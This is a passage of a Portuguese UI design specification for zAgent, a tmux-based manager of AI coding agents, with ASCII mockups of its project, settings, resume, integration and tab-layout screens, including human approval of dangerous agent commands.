|  [ ] -         sem agente    worktree            .zagent/worktrees/velho                                     |
|                                                                                                              |
| Nunca mexe em agente rodando. Só apaga dentro de .zagent/. Pela linha de comando: zagent clean.              |
| ↑↓ escolher  espaço marcar  D apagar marcados  esc voltar                                            ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Nível 2 e nível 3 (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Limpeza  zagent                                            |
| Apagar 3 itens juntados?                                   |
|   2 worktrees e 3 branches. Tudo já está em main.          |
|                                                            |
| s apagar  n voltar                                         |
|                                                            |
| Limpeza  zagent                                            |
| ! Entre os marcados há trabalho não juntado:               |
|   docs: 2 commits só na branch zagent/docs                 |
|   cache: 3 arquivos não salvos no worktree                 |
| Isso se perde e não dá para desfazer.                      |
|                                                            |
| Para confirmar, digite apagar:                             |
| > _                                                        |
| enter apagar  esc voltar                                   |
+------------------------------------------------------------+
```

*Nível 2 e nível 3 (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Limpeza  zagent                                                                                              |
| Apagar 3 itens juntados? São 2 worktrees e 3 branches. Tudo já está em main.                                 |
|                                                                                                              |
| s apagar  n voltar                                                                                           |
|                                                                                                              |
| Limpeza  zagent                                                                                              |
| ! Entre os marcados há trabalho não juntado: docs (2 commits só na branch zagent/docs) e cache (3 arquivos   |
|   não salvos no worktree). Isso se perde e não dá para desfazer.                                             |
| Para confirmar, digite apagar:                                                                               |
| > _                                                                                                          |
| enter apagar  esc voltar                                                                                     |
+--------------------------------------------------------------------------------------------------------------+
```

*Carregando, vazio, erro e resultado (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Limpeza  zagent                                            |
| Procurando worktrees e branches zagent/*…                  |
|                                                            |
| esc voltar                                         ? ajuda |
|                                                            |
| Limpeza  zagent                                            |
| Nada para limpar: não há worktrees nem branches            |
| zagent/* neste projeto.                                    |
| esc voltar                                         ? ajuda |
|                                                            |
| Limpeza  zagent                                            |
| ✗ Não consegui listar: git worktree list falhou.           |
| esc voltar                                         ? ajuda |
|                                                            |
| Limpeza  zagent                                      feito |
| ✓ 4 itens apagados.                                        |
| ✗ worktree velho: o caminho real fica fora de              |
|   .zagent/ (/home/ana/outro). Não apaguei.                 |
|                                                            |
| esc voltar                                         ? ajuda |
+------------------------------------------------------------+
```

*Carregando, vazio, erro e resultado (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Limpeza  zagent                                                                                              |
| Procurando worktrees e branches zagent/*…                                                                    |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Limpeza  zagent                                                                                              |
| Nada para limpar: não há worktrees nem branches zagent/* neste projeto.                                      |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Limpeza  zagent                                                                                              |
| ✗ Não consegui listar: git worktree list falhou (fatal: not a git repository).                               |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Limpeza  zagent                                                                                        feito |
| ✓ 4 itens apagados.                                                                                          |
| ✗ worktree velho: o caminho real fica fora de .zagent/ (/home/ana/outro). Não apaguei.                       |
| esc voltar                                                                                           ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.7 Abrir projeto (`o`) e troca de projeto (`[` `]`)

**Abrir projeto.** A tela tem o campo `Abrir pasta`, que começa ativo, e duas listas: `Abertos` (projetos desta sessão, com contadores, e `este` no projeto atual) e `Recentes` (`projects.recent`).

- Digitar escreve no campo. `~` vale como a pasta pessoal.
- `↓` passa do campo para a lista; `↑` no primeiro item volta ao campo.
- `enter` no campo abre a pasta digitada. `enter` num item abre o projeto recente ou mostra o projeto aberto.
- Um projeto novo abre com o agente principal padrão (`agents.defaultMain`). No layout largo, ganha uma janela; no estreito, ganha a janela `Trabalho·<projeto>` e passa a ser o projeto em foco.
- Estados: lista vazia (`Nenhum projeto recente. Digite o caminho de uma pasta e tecle enter.`), abrindo, pasta não encontrada, pasta sem git (aviso de nível 1: `enter abrir assim`), projeto já aberto (`site já estava aberto. Mostrando site.`), sucesso (`✓ loja aberto.`).

```text
+-- 60 colunas ----------------------------------------------+
| Projetos                                               ! 2 |
| Abrir pasta                                                |
|❯ > ~/dev/loja_                                             |
|                                                            |
| Abertos                                                    |
|    zagent           ~/dev/zagent        ▸1 !1  este        |
|    site             ~/dev/site              !1             |
| Recentes                                                   |
|    api-pagamentos   ~/dev/api-pagamentos                   |
|    blog             ~/blog                                 |
|                                                            |
| enter abrir  ↓ lista  esc voltar                   ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Projetos                                                                                      ! 2 aprovações |
| Abrir pasta                                                                                                  |
|   > ~/dev/                                                                                                   |
|                                                                                                              |
| Abertos                                                                                                      |
|    zagent           ~/dev/zagent                       ▸ 1 rodando  ! 1 aprovação   este                     |
|    site             ~/dev/site                                      ! 1 aprovação                            |
| Recentes                                                                                                     |
|❯   api-pagamentos   ~/dev/api-pagamentos                            aberto há 2 dias                         |
|    blog             ~/blog                                          aberto há 3 semanas                      |
|                                                                                                              |
| enter abrir  ↑↓ escolher  digite para escrever um caminho  esc voltar                                ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Vazio, abrindo, erro, sem git e sucesso (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Projetos                                                   |
| Abrir pasta                                                |
|❯ > _                                                       |
| Nenhum projeto recente. Digite o caminho de uma            |
| pasta e tecle enter.                                       |
| enter abrir  esc voltar                            ? ajuda |
|                                                            |
| Projetos                                                   |
| Abrir pasta                                                |
|❯ > ~/dev/loja                                              |
| Abrindo ~/dev/loja…                                        |
|                                                            |
| Projetos                                                   |
| Abrir pasta                                                |
|❯ > ~/dev/lojaa_                                            |
| ✗ Pasta não encontrada: ~/dev/lojaa                        |
| enter abrir  esc voltar                            ? ajuda |
|                                                            |
| Projetos                                                   |
| Abrir pasta                                                |
|❯ > ~/notas                                                 |
| ! ~/notas não é um repositório git. Os agentes vão         |
|   trabalhar direto na pasta, sem isolamento.               |
|                                                            |
| enter abrir assim  esc voltar                              |
|                                                            |
| z  loja 4/4                                            ! 2 |
|                                                            |
| ✓ loja aberto.                                             |
+------------------------------------------------------------+
```

*Vazio, erro, sem git e já aberto (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Projetos                                                                                                     |
| Abrir pasta                                                                                                  |
|❯ > _                                                                                                         |
| Nenhum projeto recente. Digite o caminho de uma pasta e tecle enter.                                         |
| enter abrir  esc voltar                                                                              ? ajuda |
|                                                                                                              |
| Projetos                                                                                                     |
| Abrir pasta                                                                                                  |
|❯ > ~/dev/lojaa_                                                                                              |
| ✗ Pasta não encontrada: ~/dev/lojaa                                                                          |
| enter abrir  esc voltar                                                                              ? ajuda |
|                                                                                                              |
| Projetos                                                                                                     |
| Abrir pasta                                                                                                  |
|❯ > ~/notas                                                                                                   |
| ! ~/notas não é um repositório git. Os agentes vão trabalhar direto na pasta, sem isolamento.                |
| enter abrir assim  esc voltar                                                                                |
|                                                                                                              |
| Projetos                                                                                                     |
| Abrir pasta                                                                                                  |
| site já estava aberto. Mostrando site.                                                                       |
+--------------------------------------------------------------------------------------------------------------+
```

**Troca de projeto.** `[` vai para o projeto anterior e `]` para o próximo, na ordem em que foram abertos, dando a volta no fim.

- Layout estreito: a janela `Agentes` passa a mostrar o projeto escolhido. O cabeçalho mostra a posição (`site 2/3`) e aparece o flash `Mostrando site (2/3).`
- Layout largo: o tmux passa para a janela do outro projeto (`select-window`).
- Com um só projeto aberto: flash `Só há um projeto aberto. Abra outro com o.`
- As aprovações continuam globais: o selo do cabeçalho não muda com a troca.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
|  (tecla ] )                                                |
|                                                            |
| z  site 2/3  ▸1 ✓2                          ! 2 aprovações |
|❯ ▸ web  RODANDO  0:31                                      |
| Mostrando site (2/3).                                      |
|                                                            |
| z  zagent                                                  |
| Só há um projeto aberto. Abra outro com o.                 |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| zAgent  zagent ▸1 !1  site !1  api-pag… ▸1                                ! 2 aprovações: tecla a no monitor |
|  (tecla ] no monitor de zagent: a aba site fica na frente)                                                   |
|                                                                                                              |
| zAgent  zagent ▸1 !1  site !1  api-pag… ▸1                                ! 2 aprovações: tecla a no monitor |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.8 Configurações (`,`)

Edita `~/.zagent/settings.json`. Em 60 colunas, a tela mostra a lista de seções e, depois do `enter`, a seção escolhida. Com 110 colunas, mostra as seções à esquerda e os campos à direita, e `tab` alterna entre as duas colunas.

**Tipos de campo:**

| Campo | Aparência | Tecla |
|---|---|---|
| caixa | `[x]` ou `[ ]` | `espaço` |
| opção única | `(*)` ou `( )` | `espaço` |
| seletor | `‹ valor ›` | `← →` |
| texto | `> valor_` ao editar | `enter` edita e grava; `esc` desfaz |

**Gravação.** Cada mudança grava na hora; não há botão "salvar". A barra de título mostra `salvo` por 2 segundos. Se a gravação falha, o campo volta ao valor anterior, e a barra de teclas mostra `✗ Não consegui salvar (EACCES). Voltou para 4.`

**Seções da v0.2:**

| Seção | Campo | Valores | Chave no arquivo |
|---|---|---|---|
| Agentes | Mostrar no menu do portal | caixa por agente (Claude Code, OpenCode); ao menos um fica marcado | `agents.enabled` |
| Agentes | Agente principal padrão | `‹ Claude Code ›`, `‹ OpenCode ›`. Nota: `O menu do portal também muda este valor.` | `agents.defaultMain` |
| Agentes | Agente dos paralelos | `‹ Claude Code ›`, `‹ o mesmo do principal ›` | `agents.defaultWorker` (`claude`, `same`) |
| Agentes › agente | Modelo do principal, Modelo dos paralelos, Modelo do revisor da integração | texto; vazio = padrão da CLI | `agents.models.<id>.main`, `.worker`, `.reviewer` |
| Comandos | Comandos perigosos dos agentes | `(*) Revisão por agente`, `( ) Perguntar`, `( ) Sim automático` | `guard.policy` (`review`, `ask`, `auto`) |
| Comandos | Prazo para você aprovar | `‹ 1 min ›` a `‹ 60 min ›`: 1, 2, 5, 10, 15, 30, 60 | `guard.approvalTimeoutSec` |
| Comandos | Comandos dos paralelos | `‹ com guarda ›`, `‹ nenhum ›` | `workers.commands` (`guarded`, `none`) |
| Limite | Agentes ao mesmo tempo | `‹ 1 ›` a `‹ 12 ›`, somando todas as abas; vale já | `workers.maxConcurrent` |
| Aparência | Cor do portal | `‹ Portal ›` …; `enter` abre a prévia da seção 3.4 | `ui.theme` |
| Abas | Layout | `‹ automático ›`, `‹ largo ›`, `‹ estreito ›`; vale na próxima abertura | `ui.layout` |

Detalhes:

- Agentes: ao lado de cada agente aparecem a versão, ou `não instalado` com o comando de instalação. `enter` num agente abre os modelos dele. Desmarcar o último agente do menu mostra `Pelo menos um agente fica no menu.` e não desmarca.
- Comandos: abaixo das opções, a tela diz `A guarda evita acidentes. Não protege contra um agente mal-intencionado.` Em "Sim automático", o texto lembra que catastrófico sempre pergunta a você.
- Uma flag da linha de comando que muda um valor só nesta sessão aparece ao lado do campo, como `(nesta sessão: --max 2)`, com `A flag vale até fechar o zAgent.`
- Campos inválidos no arquivo voltam ao padrão. A lista de seções mostra um aviso em `warn` com o campo e o valor antigo: `! 2 campos inválidos voltaram ao padrão: guard.policy (era "talvez"), ui.theme (era "rosa").` O aviso some na próxima gravação.
- Carregando: `procurando…` ao lado de cada agente, enquanto o zAgent procura as versões.

*Lista de seções (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Configurações                                              |
|❯ Agentes     menu do portal, padrão e modelos              |
|  Comandos    aprovação de comandos perigosos               |
|  Limite      agentes ao mesmo tempo                        |
|  Aparência   cor do portal                                 |
|  Abas        layout das abas do tmux                       |
|                                                            |
| Arquivo: ~/.zagent/settings.json                           |
|                                                            |
| enter abrir  ↑↓ escolher  esc voltar               ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Agentes                              salvo |
| Mostrar no menu do portal (espaço liga e desliga)          |
|❯ [x] Claude Code   2.1.335   padrão                        |
|  [x] OpenCode      não instalado                           |
|        Instale com: npm install -g opencode-ai             |
|                                                            |
|  Agente principal padrão   ‹ Claude Code ›                 |
|    O menu do portal também muda este valor.                |
|  Agente dos paralelos      ‹ Claude Code ›                 |
|    Outra opção: ‹ o mesmo do principal ›.                  |
|                                                            |
| espaço mostrar  enter modelos  ←→ mudar            ? ajuda |
+------------------------------------------------------------+
```

*Modelos de um agente, campo em edição (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Agentes › Claude Code                      |
| Claude Code 2.1.335 (comando claude)                       |
| Guarda de comandos: hook do zAgent.                        |
|                                                            |
|  Mostrar no menu do portal        [x]                      |
|  Modelo do principal              padrão da CLI            |
|❯ Modelo dos paralelos             > sonnet_                |
|  Modelo do revisor da integração  padrão da CLI            |
|                                                            |
| Nome do modelo como a CLI aceita. Vazio = padrão da        |
| CLI.                                                       |
|                                                            |
| enter salvar  esc desfazer                         ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Configurações › Agentes                                                                                salvo |
|❯ Agentes     │ Mostrar no menu do portal (espaço liga e desliga)                                             |
|  Comandos    │ ❯ [x] Claude Code   2.1.335   guarda: hook do zAgent              padrão                      |
|  Limite      │   [x] OpenCode      1.4.2     guarda: plugin do zAgent (task bloqueada)                       |
|  Aparência   │                                                                                               |
|  Abas        │ Agente principal padrão   ‹ Claude Code ›            O menu do portal também muda este valor. |
|              │ Agente dos paralelos      ‹ Claude Code ›            ou ‹ o mesmo do principal ›              |
|              │                                                                                               |
|              │ Modelos de Claude Code    principal ‹ padrão da CLI ›   paralelos ‹ sonnet ›                  |
|              │                           revisor da integração ‹ padrão da CLI ›                             |
|                                                                                                              |
| ↑↓ campo  espaço marcar  ←→ mudar  enter editar  tab seções  esc voltar                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Comandos                                   |
| Comandos perigosos dos agentes                             |
|❯ (*) Revisão por agente                                    |
|      Um revisor de comandos aprova ou recusa. Na           |
|      dúvida, pergunta a você.                              |
|  ( ) Perguntar                                             |
|      Você aprova cada um na tela de aprovações (a).        |
|  ( ) Sim automático                                        |
|      Libera tudo, menos catastrófico: esse sempre          |
|      pergunta a você.                                      |
|                                                            |
|  Prazo para você aprovar   ‹ 10 min ›                      |
|    Sem resposta no prazo, o comando é recusado.            |
|  Comandos dos paralelos    ‹ com guarda ›                  |
|    Ou ‹ nenhum ›: os paralelos não rodam comandos.         |
|                                                            |
| A guarda evita acidentes. Não protege contra um            |
| agente mal-intencionado.                                   |
| espaço escolher  ←→ mudar  esc voltar              ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Configurações › Comandos  (nesta sessão: --permission ask)                                                   |
|  Agentes     │ Comandos perigosos dos agentes                                                                |
|❯ Comandos    │ ❯ (*) Revisão por agente   um revisor de comandos aprova ou recusa; na dúvida, pergunta a você|
|  Limite      │   ( ) Perguntar            você aprova cada um na tela de aprovações (a)                      |
|  Aparência   │   ( ) Sim automático       libera tudo, menos catastrófico: esse sempre pergunta a você       |
|  Abas        │                                                                                               |
|              │ Prazo para você aprovar   ‹ 10 min ›       sem resposta no prazo, o comando é recusado        |
|              │ Comandos dos paralelos    ‹ com guarda ›   ou ‹ nenhum ›: os paralelos não rodam comandos     |
|              │                                                                                               |
|              │ A guarda evita acidentes. Não protege contra um agente mal-intencionado.                      |
|                                                                                                              |
|                                                                                                              |
| ↑↓ campo  espaço marcar  ←→ mudar  enter editar  tab seções  esc voltar                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Limite                                     |
|❯ Agentes ao mesmo tempo   ‹ 4 ›                            |
|    Somando todas as abas (1 a 12). Vale já: quem           |
|    está na fila começa quando abrir vaga.                  |
|                                                            |
| ←→ mudar  esc voltar                               ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Configurações › Limite                                                                                 salvo |
|  Agentes     │ Agentes ao mesmo tempo   ‹ 4 ›   somando todas as abas (1 a 12)                               |
|  Comandos    │   Vale já: quem está na fila começa quando abrir vaga. Quem já roda não para.                 |
|❯ Limite      │                                                                                               |
|  Aparência   │                                                                                               |
|  Abas        │                                                                                               |
| ↑↓ campo  espaço marcar  ←→ mudar  enter editar  tab seções  esc voltar                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Aparência                                  |
|❯ Cor do portal   ‹ Portal ›                                |
|    Enter abre a prévia. Vale para o portal, o              |
|    monitor e as abas do tmux.                              |
| Cores deste terminal: 256 (TERM=tmux-256color).            |
| Sem cor: abra o zAgent com NO_COLOR=1.                     |
|                                                            |
| enter prévia  ←→ mudar  esc voltar                 ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Abas                                       |
|❯ Layout   ‹ automático ›                                   |
|    Automático: largo a partir de 110 colunas.              |
|    Agora: 60 colunas, estreito.                            |
| Vale na próxima vez que você abrir o zAgent.               |
|                                                            |
| ←→ mudar  esc voltar                               ? ajuda |
+------------------------------------------------------------+
```

*Aparência e abas (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Configurações › Aparência                                                                                    |
|  Agentes     │ ❯ Cor do portal   ‹ Portal ›   enter abre a prévia; vale para o portal, o monitor e as abas   |
|  Comandos    │                                                                                               |
|  Limite      │ Cores deste terminal: 24 bits (COLORTERM=truecolor). Sem cor: abra o zAgent com NO_COLOR=1.   |
|❯ Aparência   │                                                                                               |
|  Abas        │                                                                                               |
| ↑↓ campo  espaço marcar  ←→ mudar  enter editar  tab seções  esc voltar                              ? ajuda |
|                                                                                                              |
| Configurações › Abas                                                                                         |
|  Agentes     │ ❯ Layout   ‹ automático ›   largo a partir de 110 colunas; agora: 160 colunas, largo          |
|  Comandos    │   Outras opções: ‹ largo › e ‹ estreito ›. Vale na próxima vez que você abrir o zAgent.       |
|  Limite      │                                                                                               |
|  Aparência   │                                                                                               |
|❯ Abas        │                                                                                               |
| ↑↓ campo  espaço marcar  ←→ mudar  enter editar  tab seções  esc voltar                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Carregando, aviso de migração, flag da sessão, erro ao salvar e salvo (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Configurações › Agentes                                    |
| Mostrar no menu do portal (espaço liga e desliga)          |
|❯ [x] Claude Code   procurando…                             |
|  [x] OpenCode      procurando…                             |
| esc voltar                                         ? ajuda |
|                                                            |
| Configurações                                              |
| ! 2 campos inválidos voltaram ao padrão:                   |
|   guard.policy (era "talvez"), ui.theme (era "rosa").      |
|   O aviso some quando você salvar qualquer mudança.        |
|❯ Agentes     menu do portal, padrão e modelos              |
| enter abrir  esc voltar                            ? ajuda |
|                                                            |
| Configurações › Limite                                     |
|  Agentes ao mesmo tempo   ‹ 3 ›  (nesta sessão: --max 2)   |
|    A flag vale até fechar o zAgent.                        |
| ←→ mudar  esc voltar                               ? ajuda |
|                                                            |
| Configurações › Limite                                     |
|  Agentes ao mesmo tempo   ‹ 5 ›                            |
| ✗ Não consegui salvar (EACCES). Voltou para 4.             |
|                                                            |
| Configurações › Limite                               salvo |
|  Agentes ao mesmo tempo   ‹ 5 ›                            |
| ←→ mudar  esc voltar                               ? ajuda |
+------------------------------------------------------------+
```

*Carregando, aviso de migração e erro ao salvar (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Configurações › Agentes                                                                                      |
|❯ Agentes     │ Mostrar no menu do portal (espaço liga e desliga)                                             |
|  Comandos    │ ❯ [x] Claude Code   procurando…                                                               |
|  Limite      │   [x] OpenCode      procurando…                                                               |
|  Aparência   │                                                                                               |
|  Abas        │                                                                                               |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Configurações                                                                                                |
| ! 2 campos inválidos voltaram ao padrão: guard.policy (era "talvez"), ui.theme (era "rosa").                 |
|   O aviso some quando você salvar qualquer mudança.                                                          |
|❯ Agentes     menu do portal, padrão e modelos                                                                |
| enter abrir  esc voltar                                                                              ? ajuda |
|                                                                                                              |
| Configurações › Limite                                                                                       |
|  Agentes ao mesmo tempo   ‹ 5 ›                                                                              |
| ✗ Não consegui salvar (EACCES: permissão negada em ~/.zagent/settings.json). Voltou para 4.                  |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.9 Retomar (`r`) e o estado interrompido

- O histórico de cada agente fica em `.zagent/state/`. Quando o zAgent abre um projeto, todo agente que estava rodando, preparando, na fila ou esperando aparece como **INTERROMPIDO** (`↯`, `interrupted`), com o aviso no topo da lista (seção 4.4).
- `r` num interrompido abre o campo `Retomar <agente>. Instrução (enter vazio = continuar):`. Com o campo vazio, o agente recebe `Continue a tarefa de onde parou.` O agente volta a PREPARANDO, depois RODANDO, e aparece o flash `✓ cache retomado.`
- Se o agente não tem sessão salva, a instrução é obrigatória: `cache não tem sessão salva. Diga o que ele deve fazer (começa do zero no mesmo worktree):`. `enter` com o campo vazio mostra `Escreva a instrução.`
- `x` arquiva: o card sai do monitor, mas o worktree e a branch ficam (a limpeza `C` mostra os dois depois).
- Erro: `✗ Não consegui retomar cache: a pasta sumiu.` O card continua interrompido.
- `r` em outro estado mostra o flash `r retoma só agentes interrompidos. Use m.`

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ↯1 ✓1                                       |
| ↯ 1 agente parou quando o zAgent fechou. r retoma.         |
|❯ ↯ cache  INTERROMPIDO  3:05                               |
|  │   Edit src/cache.ts                                     |
|  │   Bash npm test -- cache                                |
|  │ Parou quando o zAgent fechou. r retoma.                 |
|  ✓ front  PRONTO  6:40                                     |
|  │ +42 -7 em 3 arquivos                           US$ 0,21 |
| Retomar cache. Instrução (enter vazio = continuar):        |
| > _                                                        |
|                                                            |
| enter retomar  esc cancelar  ctrl+u limpar         ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ↯ 1 interrompido  ✓ 1 pronto  US$ 0,33                                                        |
| ↯ 1 agente parou quando o zAgent fechou. Selecione e tecle r para retomar.                                   |
|❯ ↯ cache         INTERROMPIDO  3:05   OpenCode  gpt-5                                                        |
|  │   Edit src/cache.ts                                                                                       |
|  │   Bash npm test -- cache                                                                                  |
|  │ Parou quando o zAgent fechou. r retoma.                                                      zagent/cache |
| Retomar cache pela sessão salva. Instrução (enter vazio = "Continue a tarefa de onde parou."):               |
| > _                                                                                                          |
|                                                                                                              |
| enter retomar  esc cancelar  ctrl+u limpar                                                           ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Sem sessão, retomado, erro e estado errado (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ↯1 ✓1                                       |
|❯ ↯ cache  INTERROMPIDO  3:05                               |
| cache não tem sessão salva. Diga o que ele deve            |
| fazer (começa do zero no mesmo worktree):                  |
| > _                                                        |
| enter retomar  esc cancelar                                |
|                                                            |
| z  zagent 1/3  ◔1 ✓1                                       |
|❯ ◔ cache  PREPARANDO  0:01                                 |
| ✓ cache retomado.                                          |
|                                                            |
| z  zagent 1/3  ↯1 ✓1                                       |
|❯ ↯ cache  INTERROMPIDO  3:05                               |
| ✗ Não consegui retomar cache: a pasta sumiu.               |
|                                                            |
| z  zagent 1/3  ↯1 ✓1                                       |
|❯ ✓ front  PRONTO  6:40                                     |
| r retoma só agentes interrompidos. Use m.                  |
+------------------------------------------------------------+
```

*Sem sessão, retomado, erro e estado errado (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ↯1 ✓1                                                                                         |
|❯ ↯ cache         INTERROMPIDO  3:05   OpenCode  gpt-5                                                        |
| cache não tem sessão salva. Diga o que ele deve fazer (começa do zero no mesmo worktree):                    |
| > _                                                                                                          |
| enter retomar  esc cancelar                                                                                  |
|                                                                                                              |
| z  zagent 1/3  ↯1 ✓1                                                                                         |
|❯ ↯ cache         INTERROMPIDO  3:05   OpenCode  gpt-5                                                        |
| ✗ Não consegui retomar cache: a pasta .zagent/worktrees/cache não existe mais. Use D para limpar o card.     |
|                                                                                                              |
| z  zagent 1/3  ↯1 ✓1                                                                                         |
|❯ ✓ front         PRONTO        6:40   Claude Code  sonnet                                                    |
| r retoma só agentes interrompidos. Para continuar front, use m (mensagem).                                   |
+--------------------------------------------------------------------------------------------------------------+
```

### 5.10 Integrar (`i`)

`i` já existe. A mudança é a confirmação de nível 1, porque o revisor da integração gasta tokens. A tela diz quais agentes prontos entram, que a branch do projeto não muda e que o revisor gasta tokens. `enter` integra e `esc` cancela. O revisor aparece como um card com o selo `integração`.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ✓2                                          |
| Integrar 2 agentes prontos (front, docs2) numa branch      |
| nova e abrir um revisor para rodar build e testes?         |
| main não muda. O revisor gasta tokens.                     |
|                                                            |
| enter integra, esc cancela.                                |
| enter integrar  esc cancelar                               |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ✓ 2 prontos                                                                                   |
| Integrar 2 agentes prontos (front, docs2) numa branch nova e abrir um revisor para rodar build e testes?     |
| main não muda. O revisor gasta tokens.                                                                       |
|                                                                                                              |
| enter integrar  esc cancelar                                                                                 |
+--------------------------------------------------------------------------------------------------------------+
```

## 6. Abas do tmux

Um hub serve todos os projetos de uma sessão do tmux. As cores das abas vêm do tema (seção 2.7). O `index.ts` de hoje já escolhe o layout pela largura: estreito abaixo de 110 colunas. `ui.layout` (`auto`, `wide`, `narrow`) e a flag `--layout` continuam valendo.

### 6.1 Layout largo: uma janela por projeto

- Cada projeto é uma janela. Os painéis são o agente principal, o shell e o monitor filtrado do projeto (seção 4.1).
- O rótulo da aba é o rótulo do projeto (seção 6.3), seguido dos contadores do projeto: ` ▸N` (agentes rodando) e ` !N` (aprovações pendentes do projeto, em `warn`).
- `status-left` é ` zAgent `.
- Cada painel tem título na borda de cima (`pane-border-status top`), vindo de `@zlabel`: `Claude Code` ou `OpenCode` no agente, `Terminal` no shell e `Agentes` no monitor. O título do painel ativo fica em `accent` e negrito; os outros em `muted`.
- `/exit` no agente principal fecha só a janela daquele projeto. Os outros projetos continuam.

*Barra de abas: sem aprovação, com aprovação, catastrófica e sino (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| zAgent  zagent ▸1  site  api-pag… ▸1                             Ctrl+b ←→ troca de painel  q no monitor sai |
|        ^^^^^^^^^^^                                                                                           |
|                                                                                                              |
| zAgent  zagent ▸1 !1  site !1  api-pag… ▸1                                ! 2 aprovações: tecla a no monitor |
|        ^^^^^^^^^^^^^^                                                     ===================================|
|                                                                                                              |
| zAgent  zagent ▸1  site !1  api-pag… ▸1                                   !! 1 aprovação: tecla a no monitor |
|        ^^^^^^^^^^^                                                        ===================================|
|                                                                                                              |
| zAgent  zagent ▸1  site !1  api-pag… ▸1                                    ! 1 aprovação: tecla a no monitor |
|        ^^^^^^^^^^^~~~~~~~~~                                                ==================================|
|                                                                                                              |
|^ aba atual   ~ aba com sino (bg sobre warn)   = status-right em warn (! ) ou catastrophic (!!)               |
+--------------------------------------------------------------------------------------------------------------+
```

### 6.2 Layout estreito: Trabalho por projeto e uma janela Agentes

- Cada projeto tem uma janela `Trabalho·<projeto>` (nome interno da janela), com o agente em cima e o shell embaixo. O rótulo da aba é só o rótulo do projeto, com os contadores do projeto.
- Uma única janela `Agentes`, a última da barra, com o monitor do projeto em foco. O rótulo é `Agentes`, e os contadores são o total de todos os projetos. A janela `Agentes` não tem título de painel (`set -w pane-border-status off`): o cabeçalho do monitor já diz o projeto.
- `status-left` é ` z `.
- Quando as abas não cabem, o tmux esconde as de fora e mostra `<` ou `>` na ponta. A aba atual fica sempre visível.

*Janela Trabalho·zagent (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
|── Claude Code · zagent ────────────────────────────────────|
| > Crie o agente api com a rota de pagamentos.              |
|                                                            |
|   Criei o agente api. Ele roda em paralelo; veja na        |
|   aba Agentes.                                             |
|                                                            |
|                                                            |
|                                                            |
|                                                            |
| >                                                          |
|── Terminal ────────────────────────────────────────────────|
| ~/dev/zagent $ git log --oneline -1                        |
| 5d2e9a0 front: formulário                                  |
| ~/dev/zagent $                                             |
|                                                            |
|                                                            |
| z  zagent ▸1 !1  site !1  api-pag…  Agentes ▸2 !2          |
+------------------------------------------------------------+
```

*Janela Agentes; ^ marca a aba atual (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ✓1                        ! 2 aprovações |
|❯ ▸ api  RODANDO  2:51                            ! aprovar |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ ! Esperando você aprovar. Tecle a.                      |
|  ✓ front  PRONTO  6:40                                     |
|  │ +42 -7 em 3 arquivos                           US$ 0,21 |
|                                                            |
|                                                            |
|                                                            |
| a aprovar (2)  s parar  d diff                     ? ajuda |
| z  zagent ▸1 !1  site !1  api-pag…  Agentes ▸2 !2          |
|                                    ^^^^^^^^^^^^^^^         |
+------------------------------------------------------------+
```

*Barra de abas: sem aprovação, com aprovação, catastrófica e com abas escondidas (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
